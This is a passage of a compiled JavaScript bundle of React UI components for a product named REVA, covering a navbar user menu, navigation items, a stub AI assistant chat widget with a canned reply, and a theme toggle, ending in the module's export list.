                                        balance.toLocaleString()
                                    ]
                                })
                            ]
                        }),
                        showCreateButton && /* @__PURE__ */ (0, import_jsx_runtime26.jsx)(Button, {
                            className: "bg-black hover:bg-black/90 text-white",
                            children: "Create"
                        }),
                        showUserMenu && user && /* @__PURE__ */ (0, import_jsx_runtime26.jsxs)(DropdownMenu, {
                            children: [
                                /* @__PURE__ */ (0, import_jsx_runtime26.jsx)(DropdownMenuTrigger, {
                                    asChild: true,
                                    children: /* @__PURE__ */ (0, import_jsx_runtime26.jsx)(Button, {
                                        variant: "ghost",
                                        size: "icon",
                                        className: "rounded-full",
                                        children: /* @__PURE__ */ (0, import_jsx_runtime26.jsxs)(Avatar, {
                                            className: "h-8 w-8",
                                            children: [
                                                /* @__PURE__ */ (0, import_jsx_runtime26.jsx)(AvatarImage, {
                                                    src: user.image,
                                                    alt: user.name || "User"
                                                }),
                                                /* @__PURE__ */ (0, import_jsx_runtime26.jsx)(AvatarFallback, {
                                                    children: user.initials || "U"
                                                })
                                            ]
                                        })
                                    })
                                }),
                                /* @__PURE__ */ (0, import_jsx_runtime26.jsxs)(DropdownMenuContent, {
                                    align: "end",
                                    children: [
                                        /* @__PURE__ */ (0, import_jsx_runtime26.jsxs)(DropdownMenuLabel, {
                                            children: [
                                                user.name && /* @__PURE__ */ (0, import_jsx_runtime26.jsx)("p", {
                                                    children: user.name
                                                }),
                                                user.email && /* @__PURE__ */ (0, import_jsx_runtime26.jsx)("p", {
                                                    className: "text-xs text-muted-foreground",
                                                    children: user.email
                                                })
                                            ]
                                        }),
                                        /* @__PURE__ */ (0, import_jsx_runtime26.jsx)(DropdownMenuSeparator, {}),
                                        /* @__PURE__ */ (0, import_jsx_runtime26.jsxs)(DropdownMenuItem, {
                                            children: [
                                                /* @__PURE__ */ (0, import_jsx_runtime26.jsx)(import_lucide_react8.User, {
                                                    className: "mr-2 h-4 w-4"
                                                }),
                                                "Profile"
                                            ]
                                        }),
                                        /* @__PURE__ */ (0, import_jsx_runtime26.jsxs)(DropdownMenuItem, {
                                            children: [
                                                /* @__PURE__ */ (0, import_jsx_runtime26.jsx)(import_lucide_react8.Settings, {
                                                    className: "mr-2 h-4 w-4"
                                                }),
                                                "Settings"
                                            ]
                                        }),
                                        /* @__PURE__ */ (0, import_jsx_runtime26.jsx)(DropdownMenuSeparator, {}),
                                        /* @__PURE__ */ (0, import_jsx_runtime26.jsxs)(DropdownMenuItem, {
                                            onClick: onLogout,
                                            children: [
                                                /* @__PURE__ */ (0, import_jsx_runtime26.jsx)(import_lucide_react8.LogOut, {
                                                    className: "mr-2 h-4 w-4"
                                                }),
                                                "Log out"
                                            ]
                                        })
                                    ]
                                })
                            ]
                        }),
                        /* @__PURE__ */ (0, import_jsx_runtime26.jsxs)(Button, {
                            variant: "ghost",
                            size: "icon",
                            className: "ml-2",
                            onClick: onLogout,
                            children: [
                                /* @__PURE__ */ (0, import_jsx_runtime26.jsx)(import_lucide_react8.LogOut, {
                                    className: "h-5 w-5"
                                }),
                                /* @__PURE__ */ (0, import_jsx_runtime26.jsx)("span", {
                                    className: "sr-only",
                                    children: "Logout"
                                })
                            ]
                        })
                    ]
                })
            ]
        })
    });
}
function NavbarItem2(param) {
    var item = param.item, pathname = param.pathname;
    if (item.children) {
        return /* @__PURE__ */ (0, import_jsx_runtime26.jsxs)(NavigationMenuItem, {
            children: [
                /* @__PURE__ */ (0, import_jsx_runtime26.jsx)(NavigationMenuTrigger, {
                    children: item.title
                }),
                /* @__PURE__ */ (0, import_jsx_runtime26.jsx)(NavigationMenuContent, {
                    children: /* @__PURE__ */ (0, import_jsx_runtime26.jsx)("ul", {
                        className: "grid w-[400px] gap-3 p-4 md:w-[500px] md:grid-cols-2 lg:w-[600px]",
                        children: item.children.map(function(child) {
                            return /* @__PURE__ */ (0, import_jsx_runtime26.jsx)("li", {
                                className: "row-span-3",
                                children: /* @__PURE__ */ (0, import_jsx_runtime26.jsx)(NavigationMenuLink, {
                                    asChild: true,
                                    children: /* @__PURE__ */ (0, import_jsx_runtime26.jsxs)(import_link5.default, {
                                        href: child.href || "#",
                                        className: "flex h-full w-full select-none flex-col justify-end rounded-md bg-gradient-to-b from-muted/50 to-muted p-6 no-underline outline-none focus:shadow-md",
                                        children: [
                                            child.icon,
                                            /* @__PURE__ */ (0, import_jsx_runtime26.jsx)("div", {
                                                className: "mb-2 mt-4 text-lg font-medium",
                                                children: child.title
                                            }),
                                            /* @__PURE__ */ (0, import_jsx_runtime26.jsx)("p", {
                                                className: "text-sm leading-tight text-muted-foreground",
                                                children: child.description
                                            })
                                        ]
                                    })
                                })
                            }, child.title);
                        })
                    })
                })
            ]
        });
    }
    return /* @__PURE__ */ (0, import_jsx_runtime26.jsx)(NavigationMenuItem, {
        children: /* @__PURE__ */ (0, import_jsx_runtime26.jsx)(import_link5.default, {
            href: item.href || "#",
            legacyBehavior: true,
            passHref: true,
            children: /* @__PURE__ */ (0, import_jsx_runtime26.jsx)(NavigationMenuLink, {
                className: cn(navigationMenuTriggerStyle(), pathname === item.href && "bg-accent text-accent-foreground", item.disabled && "cursor-not-allowed opacity-60"),
                children: item.title
            })
        })
    });
}
function MobileNavItem3(param) {
    var item = param.item, pathname = param.pathname;
    var _React15_useState = _sliced_to_array(React15.useState(false), 2), isOpen = _React15_useState[0], setIsOpen = _React15_useState[1];
    if (item.children) {
        return /* @__PURE__ */ (0, import_jsx_runtime26.jsxs)("div", {
            className: "flex flex-col",
            children: [
                /* @__PURE__ */ (0, import_jsx_runtime26.jsxs)("button", {
                    className: "flex items-center justify-between py-2 text-base font-medium",
                    onClick: function() {
                        return setIsOpen(!isOpen);
                    },
                    children: [
                        item.title,
                        /* @__PURE__ */ (0, import_jsx_runtime26.jsx)(import_lucide_react8.ChevronDown, {
                            className: cn("h-4 w-4 transition-transform", isOpen && "rotate-180")
                        })
                    ]
                }),
                isOpen && /* @__PURE__ */ (0, import_jsx_runtime26.jsx)("div", {
                    className: "ml-4 mt-2 flex flex-col gap-2",
                    children: item.children.map(function(child) {
                        return /* @__PURE__ */ (0, import_jsx_runtime26.jsx)(import_link5.default, {
                            href: child.href || "#",
                            className: cn("py-2 text-sm", pathname === child.href && "font-medium text-primary", child.disabled && "cursor-not-allowed opacity-60"),
                            children: child.title
                        }, child.title);
                    })
                })
            ]
        });
    }
    return /* @__PURE__ */ (0, import_jsx_runtime26.jsx)(import_link5.default, {
        href: item.href || "#",
        className: cn("py-2 text-base font-medium", pathname === item.href && "text-primary", item.disabled && "cursor-not-allowed opacity-60"),
        children: item.title
    });
}
var defaultNavItems2 = [
    {
        title: "About",
        href: "/about"
    },
    {
        title: "Pricing",
        href: "/pricing"
    },
    {
        title: "Contact",
        href: "/contact"
    }
];
// src/components/new-navbar/ai-assistant.tsx
var React16 = __toESM(require("react"));
var import_lucide_react9 = require("lucide-react");
var import_jsx_runtime27 = require("react/jsx-runtime");
function AiAssistant() {
    var _React16_useState = _sliced_to_array(React16.useState(false), 2), isOpen = _React16_useState[0], setIsOpen = _React16_useState[1];
    var _React16_useState1 = _sliced_to_array(React16.useState(false), 2), isMinimized = _React16_useState1[0], setIsMinimized = _React16_useState1[1];
    var _React16_useState2 = _sliced_to_array(React16.useState(""), 2), input = _React16_useState2[0], setInput = _React16_useState2[1];
    var _React16_useState3 = _sliced_to_array(React16.useState([
        {
            id: "1",
            content: "Hello! How can I help you today?",
            role: "assistant",
            timestamp: /* @__PURE__ */ new Date()
        }
    ]), 2), messages = _React16_useState3[0], setMessages = _React16_useState3[1];
    var messagesEndRef = React16.useRef(null);
    var scrollToBottom = function() {
        var _messagesEndRef_current;
        (_messagesEndRef_current = messagesEndRef.current) === null || _messagesEndRef_current === void 0 ? void 0 : _messagesEndRef_current.scrollIntoView({
            behavior: "smooth"
        });
    };
    React16.useEffect(function() {
        if (isOpen && !isMinimized) {
            scrollToBottom();
        }
    }, [
        messages,
        isOpen,
        isMinimized
    ]);
    var handleSendMessage = function(e) {
        e.preventDefault();
        if (!input.trim()) return;
        var userMessage = {
            id: Date.now().toString(),
            content: input,
            role: "user",
            timestamp: /* @__PURE__ */ new Date()
        };
        setMessages(function(prev) {
            return _to_consumable_array(prev).concat([
                userMessage
            ]);
        });
        setInput("");
        setTimeout(function() {
            var assistantMessage = {
                id: (Date.now() + 1).toString(),
                content: "I'm your AI assistant. I'm here to help with any questions about REVA.",
                role: "assistant",
                timestamp: /* @__PURE__ */ new Date()
            };
            setMessages(function(prev) {
                return _to_consumable_array(prev).concat([
                    assistantMessage
                ]);
            });
        }, 1e3);
    };
    return /* @__PURE__ */ (0, import_jsx_runtime27.jsxs)("div", {
        className: "fixed bottom-4 right-4 z-50 flex flex-col items-end",
        children: [
            isOpen && /* @__PURE__ */ (0, import_jsx_runtime27.jsxs)("div", {
                className: cn("mb-2 w-80 rounded-lg border bg-background shadow-lg transition-all duration-200 ease-in-out", isMinimized ? "h-14" : "h-96"),
                children: [
                    /* @__PURE__ */ (0, import_jsx_runtime27.jsxs)("div", {
                        className: "flex items-center justify-between border-b p-3",
                        children: [
                            /* @__PURE__ */ (0, import_jsx_runtime27.jsxs)("div", {
                                className: "flex items-center gap-2",
                                children: [
                                    /* @__PURE__ */ (0, import_jsx_runtime27.jsx)(Avatar, {
                                        className: "h-6 w-6",
                                        children: /* @__PURE__ */ (0, import_jsx_runtime27.jsx)(AvatarFallback, {
                                            className: "bg-primary text-primary-foreground",
                                            children: "AI"
                                        })
                                    }),
                                    /* @__PURE__ */ (0, import_jsx_runtime27.jsx)("span", {
                                        className: "font-medium",
                                        children: "REVA Assistant"
                                    })
                                ]
                            }),
                            /* @__PURE__ */ (0, import_jsx_runtime27.jsxs)("div", {
                                className: "flex items-center gap-1",
                                children: [
                                    /* @__PURE__ */ (0, import_jsx_runtime27.jsx)(Button, {
                                        variant: "ghost",
                                        size: "icon",
                                        className: "h-6 w-6",
                                        onClick: function() {
                                            return setIsMinimized(!isMinimized);
                                        },
                                        children: isMinimized ? /* @__PURE__ */ (0, import_jsx_runtime27.jsx)(import_lucide_react9.Maximize2, {
                                            className: "h-4 w-4"
                                        }) : /* @__PURE__ */ (0, import_jsx_runtime27.jsx)(import_lucide_react9.Minimize2, {
                                            className: "h-4 w-4"
                                        })
                                    }),
                                    /* @__PURE__ */ (0, import_jsx_runtime27.jsx)(Button, {
                                        variant: "ghost",
                                        size: "icon",
                                        className: "h-6 w-6",
                                        onClick: function() {
                                            return setIsOpen(false);
                                        },
                                        children: /* @__PURE__ */ (0, import_jsx_runtime27.jsx)(import_lucide_react9.X, {
                                            className: "h-4 w-4"
                                        })
                                    })
                                ]
                            })
                        ]
                    }),
                    !isMinimized && /* @__PURE__ */ (0, import_jsx_runtime27.jsxs)(import_jsx_runtime27.Fragment, {
                        children: [
                            /* @__PURE__ */ (0, import_jsx_runtime27.jsxs)("div", {
                                className: "flex-1 overflow-y-auto p-3 h-[calc(100%-7rem)]",
                                children: [
                                    messages.map(function(message) {
                                        return /* @__PURE__ */ (0, import_jsx_runtime27.jsx)("div", {
                                            className: cn("mb-3 max-w-[80%] rounded-lg p-3", message.role === "user" ? "ml-auto bg-primary text-primary-foreground" : "bg-muted"),
                                            children: message.content
                                        }, message.id);
                                    }),
                                    /* @__PURE__ */ (0, import_jsx_runtime27.jsx)("div", {
                                        ref: messagesEndRef
                                    })
                                ]
                            }),
                            /* @__PURE__ */ (0, import_jsx_runtime27.jsx)("form", {
                                onSubmit: handleSendMessage,
                                className: "border-t p-3",
                                children: /* @__PURE__ */ (0, import_jsx_runtime27.jsxs)("div", {
                                    className: "flex gap-2",
                                    children: [
                                        /* @__PURE__ */ (0, import_jsx_runtime27.jsx)(Input, {
                                            placeholder: "Type a message...",
                                            value: input,
                                            onChange: function(e) {
                                                return setInput(e.target.value);
                                            },
                                            className: "flex-1"
                                        }),
                                        /* @__PURE__ */ (0, import_jsx_runtime27.jsx)(Button, {
                                            type: "submit",
                                            size: "icon",
                                            className: "bg-primary",
                                            children: /* @__PURE__ */ (0, import_jsx_runtime27.jsx)(import_lucide_react9.Send, {
                                                className: "h-4 w-4"
                                            })
                                        })
                                    ]
                                })
                            })
                        ]
                    })
                ]
            }),
            /* @__PURE__ */ (0, import_jsx_runtime27.jsx)(Button, {
                onClick: function() {
                    return setIsOpen(!isOpen);
                },
                className: "h-12 w-12 rounded-full bg-primary shadow-lg",
                children: /* @__PURE__ */ (0, import_jsx_runtime27.jsx)(import_lucide_react9.Bot, {
                    className: "h-6 w-6"
                })
            })
        ]
    });
}
// src/components/new-navbar/theme-provider.tsx
var import_next_themes5 = require("next-themes");
var import_jsx_runtime28 = require("react/jsx-runtime");
function ThemeProvider(_param) {
    var children = _param.children, props = _object_without_properties(_param, [
        "children"
    ]);
    return /* @__PURE__ */ (0, import_jsx_runtime28.jsx)(import_next_themes5.ThemeProvider, _object_spread_props(_object_spread({}, props), {
        themes: [
            "light",
            "dark",
            "system",
            "glass"
        ],
        children: children
    }));
}
// src/components/new-navbar/theme-toggle.tsx
var import_lucide_react10 = require("lucide-react");
var import_next_themes6 = require("next-themes");
var import_jsx_runtime29 = require("react/jsx-runtime");
function ThemeToggle2() {
    var setTheme = (0, import_next_themes6.useTheme)().setTheme;
    return /* @__PURE__ */ (0, import_jsx_runtime29.jsxs)(DropdownMenu, {
        children: [
            /* @__PURE__ */ (0, import_jsx_runtime29.jsx)(DropdownMenuTrigger, {
                asChild: true,
                children: /* @__PURE__ */ (0, import_jsx_runtime29.jsxs)(Button, {
                    variant: "ghost",
                    size: "icon",
                    children: [
                        /* @__PURE__ */ (0, import_jsx_runtime29.jsx)(import_lucide_react10.Sun, {
                            className: "h-[1.2rem] w-[1.2rem] rotate-0 scale-100 transition-all dark:-rotate-90 dark:scale-0"
                        }),
                        /* @__PURE__ */ (0, import_jsx_runtime29.jsx)(import_lucide_react10.Moon, {
                            className: "absolute h-[1.2rem] w-[1.2rem] rotate-90 scale-0 transition-all dark:rotate-0 dark:scale-100"
                        }),
                        /* @__PURE__ */ (0, import_jsx_runtime29.jsx)("span", {
                            className: "sr-only",
                            children: "Toggle theme"
                        })
                    ]
                })
            }),
            /* @__PURE__ */ (0, import_jsx_runtime29.jsxs)(DropdownMenuContent, {
                align: "end",
                children: [
                    /* @__PURE__ */ (0, import_jsx_runtime29.jsx)(DropdownMenuItem, {
                        onClick: function() {
                            return setTheme("light");
                        },
                        children: "Light"
                    }),
                    /* @__PURE__ */ (0, import_jsx_runtime29.jsx)(DropdownMenuItem, {
                        onClick: function() {
                            return setTheme("dark");
                        },
                        children: "Dark"
                    }),
                    /* @__PURE__ */ (0, import_jsx_runtime29.jsx)(DropdownMenuItem, {
                        onClick: function() {
                            return setTheme("system");
                        },
                        children: "System"
                    })
                ]
            })
        ]
    });
}
// Annotate the CommonJS export names for ESM import in node:
0 && (module.exports = {
    AiAssistant: AiAssistant,
    Button: Button,
    Card: Card,
    CardContent: CardContent,
    CardDescription: CardDescription,
    CardFooter: CardFooter,
    CardHeader: CardHeader,
    CardTitle: CardTitle,
    Collapsible: Collapsible,
    CollapsibleContent: CollapsibleContent,
    CollapsibleTrigger: CollapsibleTrigger,
    DropdownMenu: DropdownMenu,
    DropdownMenuCheckboxItem: DropdownMenuCheckboxItem,
    DropdownMenuContent: DropdownMenuContent,
    DropdownMenuGroup: DropdownMenuGroup,
    DropdownMenuItem: DropdownMenuItem,
    DropdownMenuLabel: DropdownMenuLabel,
    DropdownMenuPortal: DropdownMenuPortal,
    DropdownMenuRadioGroup: DropdownMenuRadioGroup,
    DropdownMenuRadioItem: DropdownMenuRadioItem,
    DropdownMenuSeparator: DropdownMenuSeparator,
    DropdownMenuShortcut: DropdownMenuShortcut,
    DropdownMenuSub: DropdownMenuSub,
    DropdownMenuSubContent: DropdownMenuSubContent,
    DropdownMenuSubTrigger: DropdownMenuSubTrigger,
    DropdownMenuTrigger: DropdownMenuTrigger,
    Input: Input,
    Label: Label,
    LoginForm: LoginForm,
    NavHistory: NavHistory,
    NavListings: NavListings,
    NavMain: NavMain,
    NavSecondary: NavSecondary,
    Navbar: Navbar,
    NavbarWrapper: NavbarWrapper,
    NewNavbar: NewNavbar,
    RevaLogo: RevaLogo,
    RevaNavbar: RevaNavbar,
    Separator: Separator,
    Sheet: Sheet,
    SheetClose: SheetClose,
    SheetContent: SheetContent,
    SheetDescription: SheetDescription,
    SheetFooter: SheetFooter,
    SheetHeader: SheetHeader,
    SheetOverlay: SheetOverlay,
    SheetPortal: SheetPortal,
    SheetTitle: SheetTitle,
    SheetTrigger: SheetTrigger,
    Sidebar: Sidebar,
    SidebarContent: SidebarContent,
    SidebarFooter: SidebarFooter,
    SidebarGroup: SidebarGroup,
    SidebarGroupAction: SidebarGroupAction,
    SidebarGroupContent: SidebarGroupContent,
    SidebarGroupLabel: SidebarGroupLabel,
    SidebarHeader: SidebarHeader,
    SidebarInput: SidebarInput,
    SidebarInset: SidebarInset,
    SidebarLeft: SidebarLeft,
    SidebarMenu: SidebarMenu,
    SidebarMenuAction: SidebarMenuAction,
    SidebarMenuBadge: SidebarMenuBadge,
    SidebarMenuButton: SidebarMenuButton,
    SidebarMenuItem: SidebarMenuItem,
    SidebarMenuSkeleton: SidebarMenuSkeleton,
    SidebarMenuSub: SidebarMenuSub,
    SidebarMenuSubButton: SidebarMenuSubButton,
    SidebarMenuSubItem: SidebarMenuSubItem,
    SidebarProvider: SidebarProvider,
    SidebarRail: SidebarRail,
    SidebarSeparator: SidebarSeparator,
    SidebarTrigger: SidebarTrigger,
    Skeleton: Skeleton,
    ThemeProvider: ThemeProvider,
    ThemeToggle: ThemeToggle,
    Tooltip: Tooltip,
    TooltipContent: TooltipContent,
    TooltipProvider: TooltipProvider,
    TooltipTrigger: TooltipTrigger,
    buttonVariants: buttonVariants,
    cn: cn,
    formatDateTime: formatDateTime,
    useIsMobile: useIsMobile,
    useSidebar: useSidebar
});
//# sourceMappingURL=index.js.map